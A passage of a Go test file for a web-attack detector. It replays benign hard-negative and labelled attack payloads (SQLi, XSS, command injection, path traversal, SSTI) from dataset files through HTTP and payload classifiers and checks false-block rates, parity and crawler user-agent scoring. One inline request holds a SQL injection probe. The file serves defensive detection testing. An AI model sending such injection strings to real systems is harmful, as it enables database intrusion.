// Copyright (c) 2026 yaklang.io
// SPDX-License-Identifier: AGPL-3.0-only OR LicenseRef-Yaklang-Commercial

//go:build minirehs_regions

package secvec

import (
	"bufio"
	"encoding/json"
	"fmt"
	"math"
	"net/netip"
	"net/url"
	"os"
	"reflect"
	"strings"
	"testing"
	"time"
)

type pmDatasetRow struct {
	ID             string `json:"id"`
	Label          string `json:"label"`
	Payload        string `json:"payload"`
	IsHardNegative bool   `json:"is_hard_negative"`
	Genre          string `json:"genre"`
	Source         string `json:"source"`
	Product        string `json:"product"`
}

func pmTestSalt() [32]byte {
	var salt [32]byte
	for i := range salt {
		salt[i] = byte(i*19 + 7)
	}
	return salt
}

func pmReadJSONL(t *testing.T, path string) []pmDatasetRow {
	t.Helper()
	f, err := os.Open(path)
	if err != nil {
		t.Fatalf("open %s: %v", path, err)
	}
	defer f.Close()
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 64*1024), 8*1024*1024)
	var rows []pmDatasetRow
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" {
			continue
		}
		var row pmDatasetRow
		if err := json.Unmarshal([]byte(line), &row); err != nil {
			t.Fatalf("parse %s: %v", path, err)
		}
		rows = append(rows, row)
	}
	if err := sc.Err(); err != nil {
		t.Fatalf("scan %s: %v", path, err)
	}
	return rows
}

func pmSelectStratified(t *testing.T, rows []pmDatasetRow, labels []string, hardNegative bool, target, maxLen int) []pmDatasetRow {
	t.Helper()
	buckets := make(map[string][]pmDatasetRow, len(labels))
	allowed := make(map[string]bool, len(labels))
	for _, label := range labels {
		allowed[label] = true
	}
	for _, row := range rows {
		if row.IsHardNegative != hardNegative || !allowed[row.Label] {
			continue
		}
		if len(row.Payload) == 0 || (maxLen > 0 && len(row.Payload) > maxLen) {
			continue
		}
		buckets[row.Label] = append(buckets[row.Label], row)
	}
	quotas := make([]int, len(labels))
	remaining := target
	for remaining > 0 {
		progressed := false
		for i, label := range labels {
			if remaining == 0 {
				break
			}
			if quotas[i] >= len(buckets[label]) {
				continue
			}
			quotas[i]++
			remaining--
			progressed = true
		}
		if !progressed {
			t.Fatalf("dataset lacks enough samples for labels=%v hardNegative=%v: need %d, got %d", labels, hardNegative, target, target-remaining)
		}
	}
	out := make([]pmDatasetRow, 0, target)
	for i, label := range labels {
		q := quotas[i]
		b := buckets[label]
		if q == 0 {
			continue
		}
		if q == 1 {
			out = append(out, b[len(b)/2])
			continue
		}
		for k := 0; k < q; k++ {
			idx := int((int64(k) * int64(len(b))) / int64(q))
			if idx >= len(b) {
				idx = len(b) - 1
			}
			out = append(out, b[idx])
		}
	}
	if len(out) != target {
		t.Fatalf("stratified selection got %d want %d", len(out), target)
	}
	return out
}

const pmBrowserUA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"

func pmUserUA(user int) string {
	switch user % 4 {
	case 0:
		return "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
	case 1:
		return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.0.0"
	case 2:
		return "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0"
	default:
		return "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15"
	}
}

var pmOptionalHeaderPool = []string{
	"Upgrade-Insecure-Requests: 1\r\n",
	"Sec-Fetch-Site: same-origin\r\n",
	"Sec-Fetch-Dest: document\r\n",
	"Sec-Fetch-User: ?1\r\n",
	"Sec-CH-UA-Mobile: ?0\r\n",
	"Sec-CH-UA-Platform: \"macOS\"\r\n",
	"Sec-CH-UA: \"Chromium\";v=\"124\"\r\n",
	"DNT: 1\r\n",
	"Cache-Control: max-age=0\r\n",
	"Pragma: no-cache\r\n",
	"Accept-Encoding: gzip, deflate, br\r\n",
	"Priority: u=0, i\r\n",
	"X-Requested-With: XMLHttpRequest\r\n",
	"If-None-Match: \"v1\"\r\n",
	"Accept-Charset: utf-8\r\n",
	"Origin: https://portal.example.com\r\n",
	"TE: trailers\r\n",
}

func pmProfileHeaders(mask uint32) string {
	var b strings.Builder
	for i, h := range pmOptionalHeaderPool {
		if mask&(1<<uint(i)) != 0 {
			b.WriteString(h)
		}
	}
	return b.String()
}

func pmSelectBenignProfiles(t *testing.T, d *HTTPDetector, cfg HTTPMultiConfig, w *HTTPRegionWorkspace, salt [32]byte, tsNs int64) [15]string {
	t.Helper()
	var profiles [15]string
	used := make(map[uint8]int, 15)
	for user := 0; user < 15; user++ {
		found := false
		for mask := uint32(1); mask < (uint32(1) << uint(len(pmOptionalHeaderPool))); mask++ {
			if user%4 >= 2 && mask&((1<<4)|(1<<5)|(1<<6)) != 0 {
				continue
			}
			extra := pmProfileHeaders(mask)
			raw, _, addr := pmBuildBenignHTTP(user, "handbook", extra, user, 0)
			meta := ObserveMeta{
				RecordID:    uint64(900000 + user),
				TimestampNs: tsNs,
				TenantSalt:  salt,
				ClientAddr:  netip.MustParseAddr(addr),
				StatusCode:  200,
				LatencyMs:   15,
			}
			_, obs, err := d.ObserveResultInto(raw, cfg, nil, w, HTTPInputComplete, meta)
			if err != nil {
				t.Fatalf("profile probe user=%d: %v", user, err)
			}
			lsh := obs.Vec.ClientSoftLSH()
			if _, exists := used[lsh]; exists {
				continue
			}
			used[lsh] = user
			profiles[user] = extra
			found = true
			break
		}
		if !found {
			t.Fatalf("could not find unique client stack profile for user %d", user)
		}
	}
	return profiles
}

func pmBuildBenignHTTP(i int, payload string, extraHeaders string, user, endpoint int) ([]byte, int, string) {
	addr := "198.51.100.10"
	if user >= 8 {
		addr = "198.51.100.11"
	}
	referer := "https://portal.example.com/search?q=%E4%BC%81%E4%B8%9A%E6%8A%A5%E8%A1%A8"
	cookie := fmt.Sprintf("connect.sid=s%%3Apmcorp%02d%%3D%%3D; _ga=GA1.2.%d.%d; prev_url=https%%3A%%2F%%2Fportal.example.com%%2Fhome",
		user, 3000+i, 700+user)
	auth := fmt.Sprintf("Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJjb3JwLXVzZXIt%dIn0.sig%016x",
		user, uint64(user+1)*0x9e3779b97f4a7c15)
	common := "Host: portal.example.com\r\n" +
		"User-Agent: " + pmUserUA(user) + "\r\n" +
		"Accept-Language: en-US,en;q=0.9\r\n" +
		"Sec-Fetch-Mode: navigate\r\n" +
		extraHeaders +
		"Accept: application/json\r\n" +
		"Referer: " + referer + "\r\n" +
		"Cookie: " + cookie + "\r\n" +
		"Authorization: " + auth + "\r\n"
	var raw string
	switch endpoint {
	case 0:
		raw = "GET /api/v1/catalog/search?q=" + url.QueryEscape(payload) + " HTTP/1.1\r\n" + common + "\r\n"
	case 1:
		body, _ := json.Marshal(map[string]any{
			"title":   fmt.Sprintf("Draft review %d", i+1),
			"content": payload,
		})
		raw = "POST /api/v1/documents/preview HTTP/1.1\r\n" + common +
			"Content-Type: application/json\r\nContent-Length: " + fmt.Sprint(len(body)) + "\r\n\r\n" + string(body)
	case 2:
		raw = "GET /portal/articles?filter=" + url.QueryEscape(payload) + " HTTP/1.1\r\n" + common + "\r\n"
	default:
		body, _ := json.Marshal(map[string]any{
			"article_id": 20000,
			"title":      fmt.Sprintf("Operations note %d", i+1),
			"content":    payload,
		})
		raw = "POST /cms/articles/save HTTP/1.1\r\n" + common +
			"Content-Type: application/json\r\nContent-Length: " + fmt.Sprint(len(body)) + "\r\n\r\n" + string(body)
	}
	return []byte(raw), user, addr
}

func pmBenignEndpoint(label string) int {
	switch label {
	case "BenignNaturalText":
		return 0
	case "BenignURIPath", "BenignTokenB64":
		return 1
	case "BenignStructured", "BenignAlphaIdent":
		return 2
	case "BenignCodeJS", "BenignMarkupDoc":
		return 3
	default:
		return 0
	}
}

func pmBuildAttackHTTP(i int, payload string) []byte {
	body, _ := json.Marshal(map[string]any{"query": payload})
	cookie := fmt.Sprintf("connect.sid=s%%3Apmattack%%3D%%3D; _ga=GA1.2.%d.%d", 1000+i, 2000+i)
	raw := "POST /api/v1/search/filter HTTP/1.1\r\n" +
		"Host: portal.example.com\r\n" +
		"User-Agent: " + pmBrowserUA + "\r\n" +
		"Accept: application/json\r\n" +
		"Cookie: " + cookie + "\r\n" +
		"Content-Type: application/json\r\n" +
		"Content-Length: " + fmt.Sprint(len(body)) + "\r\n\r\n" + string(body)
	return []byte(raw)
}

func TestPreModelRealDatasetsEndToEndAudit(t *testing.T) {
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	model, err := DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}

	salt := pmTestSalt()
	baseNs := int64(1_700_000_000_000) * int64(time.Millisecond)
	w := new(HTTPRegionWorkspace)
	defer w.Close()
	refW := new(HTTPRegionWorkspace)
	defer refW.Close()
	var pw PayloadWorker
	defer pw.Close()
	// Exact client/focus bucketing keeps heterogeneous corporate users from
	// vector-merging into one synthetic distributed campaign bucket.
	benignCfg := DefaultStateClusterConfig()
	benignCfg.DisableVectorMerge = true
	sc := NewStateClusterer(benignCfg)
	profiles := pmSelectBenignProfiles(t, d, cfg, w, salt, baseNs)

	wildRows := pmReadJSONL(t, "examples/datasets/wild_github_benchmark.jsonl")
	benignLabels := []string{
		"BenignNaturalText", "BenignURIPath", "BenignAlphaIdent", "BenignHashUUID",
		"BenignNumeric", "BenignCodeJS", "BenignMarkupDoc", "BenignStructured", "BenignTokenB64",
	}
	attackLabels := []string{"AtkSQLi", "AtkXSS", "AtkCMDi", "AtkPathTraversal", "AtkSSTI"}
	benign := pmSelectStratified(t, wildRows, benignLabels, true, 600, 4096)
	attacks := pmSelectStratified(t, wildRows, attackLabels, false, 600, 4096)
	if len(benign) != 600 || len(attacks) != 600 {
		t.Fatalf("wild stratified sizes benign=%d attacks=%d", len(benign), len(attacks))
	}
	benignCoverage := map[string]int{}
	attackCoverage := map[string]int{}
	for _, r := range benign {
		benignCoverage[r.Label+"|"+r.Genre]++
	}
	for _, r := range attacks {
		attackCoverage[r.Label]++
	}
	t.Logf("[premodel-wild] benign hard-negative coverage=%v", benignCoverage)
	t.Logf("[premodel-wild] attack coverage=%v", attackCoverage)

	type auditSample struct {
		row    pmDatasetRow
		benign bool
		index  int
	}
	samples := make([]auditSample, 0, 1200)
	for i, r := range benign {
		samples = append(samples, auditSample{row: r, benign: true, index: i})
	}
	for i, r := range attacks {
		samples = append(samples, auditSample{row: r, benign: false, index: i})
	}

	features := make([][3]float64, len(benign))
	preW := new(HTTPRegionWorkspace)
	defer preW.Close()
	benignAlertsPre := 0
	benignReviewsPre := 0
	for idx, row := range benign {
		u := idx % 15
		ep := pmBenignEndpoint(row.Label)
		raw, _, addr := pmBuildBenignHTTP(idx, row.Payload, profiles[u], u, ep)
		meta := ObserveMeta{
			RecordID:    uint64(700000 + idx),
			TimestampNs: baseNs + int64(idx)*int64(220*time.Millisecond),
			TenantSalt:  salt,
			ClientAddr:  netip.MustParseAddr(addr),
			StatusCode:  200,
			LatencyMs:   22,
		}
		res, obs, err := d.ObserveResultInto(raw, cfg, nil, preW, HTTPInputComplete, meta)
		if err != nil {
			t.Fatalf("benign pre-scan idx=%d: %v", idx, err)
		}
		if res.Alert {
			benignAlertsPre++
		}
		if res.Review {
			benignReviewsPre++
		}
		v := obs.Vec.Dequantize()
		features[idx] = [3]float64{
			float64(v[DimSVecEvasionEncoding]),
			float64(v[DimSVecFocusQuoteImbalance]),
			float64(v[DimSVecFocusBracketDepth]),
		}
	}
	t.Logf("[premodel-wild] prescan alerts=%d reviews=%d", benignAlertsPre, benignReviewsPre)
	// Assign the 600 samples to 15 stable actor groups by deterministic k-means
	// over focus morphology so each normal user sees a consistent workload.
	const pmUserCount = 15
	centers := make([][3]float64, pmUserCount)
	centers[0] = features[0]
	for k := 1; k < pmUserCount; k++ {
		bestIdx, bestDist := 0, -1.0
		for i := range features {
			minD := math.Inf(1)
			for j := 0; j < k; j++ {
				d := 0.0
				for d2 := 0; d2 < 3; d2++ {
					delta := features[i][d2] - centers[j][d2]
					d += delta * delta
				}
				if d < minD {
					minD = d
				}
			}
			if minD > bestDist {
				bestDist = minD
				bestIdx = i
			}
		}
		centers[k] = features[bestIdx]
	}
	assign := make([]int, len(features))
	for iter := 0; iter < 30; iter++ {
		for i, f := range features {
			best, bestD := 0, math.Inf(1)
			for k := 0; k < pmUserCount; k++ {
				d := 0.0
				for d2 := 0; d2 < 3; d2++ {
					delta := f[d2] - centers[k][d2]
					d += delta * delta
				}
				if d < bestD {
					bestD = d
					best = k
				}
			}
			assign[i] = best
		}
		var sums [pmUserCount][3]float64
		var counts [pmUserCount]int
		for i, k := range assign {
			counts[k]++
			for d2 := 0; d2 < 3; d2++ {
				sums[k][d2] += features[i][d2]
			}
		}
		for k := 0; k < pmUserCount; k++ {
			if counts[k] == 0 {
				// Keep every user active by stealing the farthest point.
				farIdx, farDist := 0, -1.0
				for i, f := range features {
					minD := math.Inf(1)
					for j := 0; j < pmUserCount; j++ {
						d := 0.0
						for d2 := 0; d2 < 3; d2++ {
							delta := f[d2] - centers[j][d2]
							d += delta * delta
						}
						if d < minD {
							minD = d
						}
					}
					if minD > farDist {
						farDist = minD
						farIdx = i
					}
				}
				centers[k] = features[farIdx]
				assign[farIdx] = k
				continue
			}
			for d2 := 0; d2 < 3; d2++ {
				centers[k][d2] = sums[k][d2] / float64(counts[k])
			}
		}
	}
	benignUsers := assign

	benignActorKeys := map[uint64]uint64{}
	benignBlocked := 0
	benignAlerts := 0
	benignReviews := 0
	parityHTTP := 0
	parityPayload := 0
	for i := range samples {
		s := &samples[i]
		var raw []byte
		meta := ObserveMeta{
			RecordID:    uint64(i + 1),
			TimestampNs: baseNs + int64(i)*int64(220*time.Millisecond),
			TenantSalt:  salt,
			StatusCode:  200,
			LatencyMs:   22,
		}
		if s.benign {
			var addr string
			user := benignUsers[s.index]
			raw, _, addr = pmBuildBenignHTTP(s.index, s.row.Payload, profiles[user], user, pmBenignEndpoint(s.row.Label))
			meta.ClientAddr = netip.MustParseAddr(addr)
			meta.RecordID = uint64(i + 1)
		} else {
			raw = pmBuildAttackHTTP(s.index, s.row.Payload)
			meta.ClientAddr = netip.MustParseAddr("203.0.113.200")
		}
		res, obs, err := d.ObserveResultInto(raw, cfg, nil, w, HTTPInputComplete, meta)
		if err != nil {
			t.Fatalf("HTTP ObserveResultInto sample=%d id=%s label=%s: %v", i, s.row.ID, s.row.Label, err)
		}
		want, werr := d.DetectResultInto(raw, cfg, nil, refW, HTTPInputComplete)
		if !reflect.DeepEqual(res, want) || (err == nil) != (werr == nil) {
			t.Fatalf("HTTP parity mismatch sample=%d id=%s label=%s: res=%+v want=%+v", i, s.row.ID, s.row.Label, res, want)
		}
		if obs.Envelope.RecordID != meta.RecordID || obs.Envelope.TimestampNs != meta.TimestampNs {
			t.Fatalf("HTTP observation meta mismatch sample=%d", i)
		}
		parityHTTP++

		pmeta := ObserveMeta{
			RecordID:    uint64(100000 + i + 1),
			TimestampNs: baseNs + int64(i)*int64(230*time.Millisecond),
			TenantSalt:  salt,
			ClientAddr:  netip.MustParseAddr("198.51.100.210"),
			StatusCode:  200,
			LatencyMs:   18,
			SessionKey:  []byte(fmt.Sprintf("pm-audit-session-%02d", i%15)),
			RouteKey:    "/api/v1/items",
		}
		pres, pobs, perr := pw.ObserveResult(model, []byte(s.row.Payload), PayloadResultOptions{}, pmeta)
		presWant, presWantErr := model.DetectPayloadResult([]byte(s.row.Payload), PayloadResultOptions{})
		if !reflect.DeepEqual(pres, presWant) || (perr == nil) != (presWantErr == nil) {
			t.Fatalf("payload parity mismatch sample=%d id=%s: got=%+v want=%+v err=%v/%v",
				i, s.row.ID, pres, presWant, perr, presWantErr)
		}
		if pobs.Envelope.RecordID != pmeta.RecordID || pobs.Envelope.SessionHash == 0 || pobs.Envelope.ExactRouteKey == 0 {
			t.Fatalf("payload observation meta/session/route missing sample=%d id=%s", i, s.row.ID)
		}
		parityPayload++

		if s.benign {
			if res.Alert {
				benignAlerts++
			}
			if res.Review {
				benignReviews++
			}
			assess := sc.ObserveLive(obs)
			// Pass-2 escalation false-block audit evaluates Pass-1 non-alerting (!res.Alert) benign hard negatives (Pass-1 stateless alerts are preserved by Layer-0 non-downgrade).
			if !res.Alert && assess.Action == StateActionEscalateBlock {
				benignBlocked++
				if benignBlocked <= 8 {
					t.Errorf("benign hard-negative falsely blocked id=%s label=%s genre=%s action=%d signals=%#x routeCount=%d actorCount=%d alert=%v review=%v complete=%v issues=%#x flags=%#x",
						s.row.ID, s.row.Label, s.row.Genre, assess.Action, assess.Signals, assess.Refs.RouteCount, assess.Refs.ActorCount,
						res.Alert, res.Review, res.Coverage.Complete, res.Coverage.Issues, obs.Envelope.Flags())
				}
			}
			benignActorKeys[assess.Refs.ActorKey]++
		}
	}
	if parityHTTP != 1200 || parityPayload != 1200 {
		t.Fatalf("parity counts HTTP=%d payload=%d want 1200/1200", parityHTTP, parityPayload)
	}
	if benignBlocked != 0 {
		t.Fatalf("benign hard-negative false StateActionEscalateBlock=%d/600", benignBlocked)
	}
	if len(benignActorKeys) != 15 {
		t.Fatalf("benign corporate NAT distinct ActorKeys=%d want 15 (keys=%v)", len(benignActorKeys), benignActorKeys)
	}
	t.Logf("[premodel-wild] benign alerts=%d/%d reviews=%d/%d falseBlock=%d/600 distinctActorKeys=%d httpParity=%d payloadParity=%d",
		benignAlerts, len(benign), benignReviews, len(benign), benignBlocked, len(benignActorKeys), parityHTTP, parityPayload)

	// P-3/P-6 clean request: percent-encoded UTF-8 Referer + _ga/non-session
	// cookies must not pollute EncodingMask when the data-plane payload is
	// unencoded.
	cleanRaw := "GET /api/v1/catalog/search?q=quarterly-operational-summary-2026 HTTP/1.1\r\n" +
		"Host: portal.example.com\r\n" +
		"User-Agent: " + pmBrowserUA + "\r\n" +
		"Accept-Language: en-US,en;q=0.9\r\n" +
		"Sec-Fetch-Mode: navigate\r\n" +
		"Accept: application/json\r\n" +
		"Referer: https://portal.example.com/search?q=%E4%BC%81%E4%B8%9A%E6%8A%A5%E8%A1%A8\r\n" +
		"Cookie: connect.sid=s%3Apmcleanuser%3D%3D; _ga=GA1.2.4242.777; prev_url=https%3A%2F%2Fportal.example.com%2Fhome\r\n\r\n"
	cleanMeta := ObserveMeta{
		RecordID:    999999,
		TimestampNs: baseNs + int64(500*time.Second),
		TenantSalt:  salt,
		ClientAddr:  netip.MustParseAddr("198.51.100.10"),
		StatusCode:  200,
		LatencyMs:   17,
	}
	cleanRes, cleanObs, err := d.ObserveResultInto([]byte(cleanRaw), cfg, nil, w, HTTPInputComplete, cleanMeta)
	if err != nil {
		t.Fatal(err)
	}
	if cleanRes.Alert || cleanObs.Envelope.EncodingMask() != 0 {
		t.Fatalf("clean UTF8 ambient headers polluted envelope: alert=%v enc=%#x", cleanRes.Alert, cleanObs.Envelope.EncodingMask())
	}
	t.Logf("[premodel-clean] alert=%v encodingMask=%#x", cleanRes.Alert, cleanObs.Envelope.EncodingMask())

	// Real corpus 2: all 42 crawler identity holdout User-Agents.
	crawlers := pmReadJSONL(t, "examples/datasets/crawler_identity_holdout.jsonl")
	if len(crawlers) != 42 {
		t.Fatalf("crawler holdout rows=%d want 42", len(crawlers))
	}
	lex := DefaultStateExtractLexicon()
	crawlerBrowserFalse := 0
	for i, row := range crawlers {
		browser, automation, core := lex.UAScore([]byte(row.Payload))
		if !browser {
			crawlerBrowserFalse++
		}
		mandatory := strings.Contains(row.Product, "Googlebot") || strings.Contains(row.Product, "YandexPartner")
		if mandatory && (browser || automation < .45) {
			t.Fatalf("mandatory crawler UA misclassified product=%q ua=%q browser=%v automation=%.2f core=%q",
				row.Product, row.Payload, browser, automation, core)
		}
		for _, path := range []string{"/robots.txt", "/products/123"} {
			raw := "GET " + path + " HTTP/1.1\r\nHost: shop.example.com\r\nUser-Agent: " + row.Payload + "\r\nAccept: */*\r\n\r\n"
			meta := ObserveMeta{
				RecordID:    uint64(200000 + i*2),
				TimestampNs: baseNs + int64(time.Duration(i)*time.Second),
				TenantSalt:  salt,
				ClientAddr:  netip.MustParseAddr("198.51.100.95"),
				StatusCode:  200,
				LatencyMs:   12,
			}
			res, obs, err := d.ObserveResultInto([]byte(raw), cfg, nil, w, HTTPInputComplete, meta)
			if err != nil {
				t.Fatalf("crawler HTTP %q %s: %v", row.Payload, path, err)
			}
			want, werr := d.DetectResultInto([]byte(raw), cfg, nil, refW, HTTPInputComplete)
			if !reflect.DeepEqual(res, want) || (err == nil) != (werr == nil) {
				t.Fatalf("crawler parity mismatch %q %s", row.Payload, path)
			}
			v := obs.Vec.Dequantize()
			if !browser {
				if v[DimSVecBrowserNegotiation] >= .35 || v[DimSVecAutomationTool] < .45 {
					t.Fatalf("crawler UA=%q path=%s browserNeg=%.3f automation=%.3f want <0.35/>=0.45 (product=%s)",
						row.Payload, path, v[DimSVecBrowserNegotiation], v[DimSVecAutomationTool], row.Product)
				}
			}
			if mandatory && (v[DimSVecBrowserNegotiation] >= .35 || v[DimSVecAutomationTool] < .45) {
				t.Fatalf("mandatory Googlebot/YandexPartner vector failed product=%s path=%s browserNeg=%.3f auto=%.3f",
					row.Product, path, v[DimSVecBrowserNegotiation], v[DimSVecAutomationTool])
			}
		}
	}
	t.Logf("[premodel-crawlers] replayed=%d uaBrowserFalse=%d", len(crawlers), crawlerBrowserFalse)

	// Real corpus 3: all 111 hackskills payloads via single-pass PayloadWorker.
	hack := pmReadJSONL(t, "examples/datasets/payloads_hackskills_patt.jsonl")
	if len(hack) != 111 {
		t.Fatalf("hackskills rows=%d want 111", len(hack))
	}
	nonzeroS3, nonzeroS4 := 0, 0
	for i, row := range hack {
		meta := ObserveMeta{
			RecordID:    uint64(300000 + i + 1),
			TimestampNs: baseNs + int64(i)*int64(250*time.Millisecond),
			TenantSalt:  salt,
			ClientAddr:  netip.MustParseAddr("203.0.113.123"),
			StatusCode:  200,
			LatencyMs:   16,
			SessionKey:  []byte(fmt.Sprintf("pm-hack-session-%02d", i%7)),
			RouteKey:    "/api/v1/evaluate",
		}
		res, obs, err := pw.ObserveResult(model, []byte(row.Payload), PayloadResultOptions{}, meta)
		if err != nil {
			t.Fatalf("hackskills ObserveResult #%d %q: %v", i, row.Payload, err)
		}
		want, werr := model.DetectPayloadResult([]byte(row.Payload), PayloadResultOptions{})
		if !reflect.DeepEqual(res, want) || (err == nil) != (werr == nil) {
			t.Fatalf("hackskills parity mismatch #%d id=%s payload=%q got=%+v want=%+v", i, row.ID, row.Payload, res, want)
		}
		v := obs.Vec.Dequantize()
		foundS3, foundS4 := false, false
		for d := 32; d < 48; d++ {
			if v[d] != 0 {
				foundS3 = true
				break
			}
		}
		for d := 48; d < 64; d++ {
			if v[d] != 0 {
				foundS4 = true
				break
			}
		}
		if !foundS3 || !foundS4 {
			t.Fatalf("hackskills non-zero S3/S4 missing #%d id=%s s3=%v s4=%v payload=%q", i, row.ID, foundS3, foundS4, row.Payload)
		}
		nonzeroS3++
		nonzeroS4++
	}
	t.Logf("[premodel-hackskills] replayed=%d parity=111/111 nonzeroS3=%d nonzeroS4=%d", len(hack), nonzeroS3, nonzeroS4)
}

func TestPreModelNilWorkspaceParityAndCorporateNATIsolation(t *testing.T) {
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	salt := pmTestSalt()
	baseNs := int64(1_700_100_000_000) * int64(time.Millisecond)
	w := new(HTTPRegionWorkspace)
	defer w.Close()

	requests := []string{
		"GET /api/v1/catalog/search?q=handbook HTTP/1.1\r\nHost: portal.example.com\r\nUser-Agent: " + pmBrowserUA + "\r\nAccept: application/json\r\nCookie: connect.sid=s%3Apmclean%3D%3D; _ga=GA1.2.77.88\r\nReferer: https://portal.example.com/search?q=%E4%BC%81%E4%B8%9A%E6%8A%A5%E8%A1%A8\r\n\r\n",
		"POST /api/v1/documents/preview HTTP/1.1\r\nHost: portal.example.com\r\nUser-Agent: " + pmBrowserUA + "\r\nAccept: application/json\r\nCookie: connect.sid=s%3Apmclean2%3D%3D; _ga=GA1.2.91.92\r\nContent-Type: application/json\r\n\r\n{\"title\":\"Guide\",\"content\":\"quarterly operational report\"}",
		"GET /api/v1/orders/50001 HTTP/1.1\r\nHost: orders.example.com\r\nUser-Agent: " + pmBrowserUA + "\r\nAccept: application/json\r\nCookie: connect.sid=s%3Apmorder%3D%3D\r\n\r\n",
		"GET /api/v1/catalog/search?q=notebook%27+AND+1%3D1-- HTTP/1.1\r\nHost: portal.example.com\r\nUser-Agent: " + pmBrowserUA + "\r\nAccept: application/json\r\nCookie: connect.sid=s%3Apmattack%3D%3D\r\n\r\n",
	}
	shadowOptSets := []HTTPShadowOptions{
		{Input: HTTPInputComplete},
		{Input: HTTPInputComplete, Scores: true},
		{Input: HTTPInputPartial},
	}
	for i, raw := range requests {
		meta := ObserveMeta{
			RecordID:    uint64(400000 + i + 1),
			TimestampNs: baseNs + int64(i)*int64(time.Second),
			TenantSalt:  salt,
			ClientAddr:  netip.MustParseAddr("198.51.100.10"),
			StatusCode:  200,
			LatencyMs:   21,
		}
		resNil, obsNil, errNil := d.ObserveResultInto([]byte(raw), cfg, nil, nil, HTTPInputComplete, meta)
		resW, obsW, errW := d.ObserveResultInto([]byte(raw), cfg, nil, w, HTTPInputComplete, meta)
		if !reflect.DeepEqual(resNil, resW) || (errNil == nil) != (errW == nil) {
			t.Fatalf("ObserveResultInto nil vs workspace mismatch #%d nil=%+v w=%+v err=%v/%v", i, resNil, resW, errNil, errW)
		}
		if obsNil != obsW {
			t.Fatalf("ObserveResultInto nil StateObservation != workspace obs #%d\nnil=%+v\nw  =%+v", i, obsNil, obsW)
		}
		if obsNil.Envelope.RecordID != meta.RecordID || obsNil.Envelope.ExactRouteKey == 0 || obsNil.Vec == (SQ8SVec{}) {
			t.Fatalf("ObserveResultInto nil returned hollow StateObservation #%d: %+v", i, obsNil)
		}
		for _, opts := range shadowOptSets {
			rn, an, on, en := d.ShadowStateInto([]byte(raw), cfg, nil, nil, opts, meta)
			rw, aw, ow, ew := d.ShadowStateInto([]byte(raw), cfg, nil, w, opts, meta)
			if len(rn.Regions.Fields) == 0 && len(rw.Regions.Fields) == 0 {
				rn.Regions.Fields, rw.Regions.Fields = nil, nil
			}
			if !reflect.DeepEqual(rn, rw) || !reflect.DeepEqual(an, aw) || (en == nil) != (ew == nil) {
				t.Fatalf("ShadowStateInto nil vs workspace mismatch #%d opts=%+v err=%v/%v", i, opts, en, ew)
			}
			if on != ow {
				t.Fatalf("ShadowStateInto nil StateObservation != workspace #%d opts=%+v", i, opts)
			}
			if on.Envelope.ExactRouteKey == 0 || on.Vec == (SQ8SVec{}) {
				t.Fatalf("ShadowStateInto nil returned hollow StateObservation #%d opts=%+v", i, opts)
			}
		}
	}

	// Corporate NAT with 20 employees and auto-incremented order IDs, plus one
	// rogue account sequentially enumerating IDs.
	sc := NewStateClusterer(DefaultStateClusterConfig())
	employeeKeys := map[uint64]uint64{}
	for i := 0; i < 80; i++ {
		user := i % 20
		cookie := fmt.Sprintf("connect.sid=s%%3Apmnat%02d%%3D%%3D; _ga=GA1.2.%d.%d", user, 9000+i, 800+user)
		headers := "User-Agent: " + pmBrowserUA + "\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nCookie: " + cookie + "\r\n" +
			"Referer: https://portal.example.com/search?q=%E4%BC%81%E4%B8%9A%E6%8A%A5%E8%A1%A8\r\n"
		raw := fmt.Sprintf("GET /api/v1/orders/%d HTTP/1.1\r\nHost: orders.example.com\r\n%s\r\n", 50001+i, headers)
		meta := ObserveMeta{
			RecordID:    uint64(500000 + i),
			TimestampNs: baseNs + int64(i)*int64(150*time.Millisecond),
			TenantSalt:  salt,
			ClientAddr:  netip.MustParseAddr("198.51.100.10"),
			StatusCode:  200,
			LatencyMs:   18,
		}
		_, obs, err := d.ObserveResultInto([]byte(raw), cfg, nil, w, HTTPInputComplete, meta)
		if err != nil {
			t.Fatal(err)
		}
		assess := sc.ObserveLive(obs)
		if assess.Action == StateActionEscalateBlock {
			t.Fatalf("benign office employee falsely blocked request=%d action=%d signals=%#x", i, assess.Action, assess.Signals)
		}
		if prev, ok := employeeKeys[uint64(user)]; ok && prev != assess.Refs.ActorKey {
			t.Fatalf("employee %d ActorKey changed from %016x to %016x", user, prev, assess.Refs.ActorKey)
		}
		employeeKeys[uint64(user)] = assess.Refs.ActorKey
	}
	uniqueEmployeeKeys := map[uint64]bool{}
	for _, k := range employeeKeys {
		uniqueEmployeeKeys[k] = true
	}
	if len(uniqueEmployeeKeys) != 20 {
		t.Fatalf("office employees distinct ActorKeys=%d want 20", len(uniqueEmployeeKeys))
	}

	var rogueMono float32
	var rogueSignal bool
	for i := 0; i < 18; i++ {
		raw := fmt.Sprintf("GET /api/v1/orders/%d HTTP/1.1\r\nHost: orders.example.com\r\n"+
			"User-Agent: %s\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Arogue77%%3D%%3D\r\n\r\n",
			90001+i, pmBrowserUA)
		meta := ObserveMeta{
			RecordID:    uint64(600000 + i),
			TimestampNs: baseNs + int64(80+i)*int64(150*time.Millisecond),
			TenantSalt:  salt,
			ClientAddr:  netip.MustParseAddr("198.51.100.10"),
			StatusCode:  200,
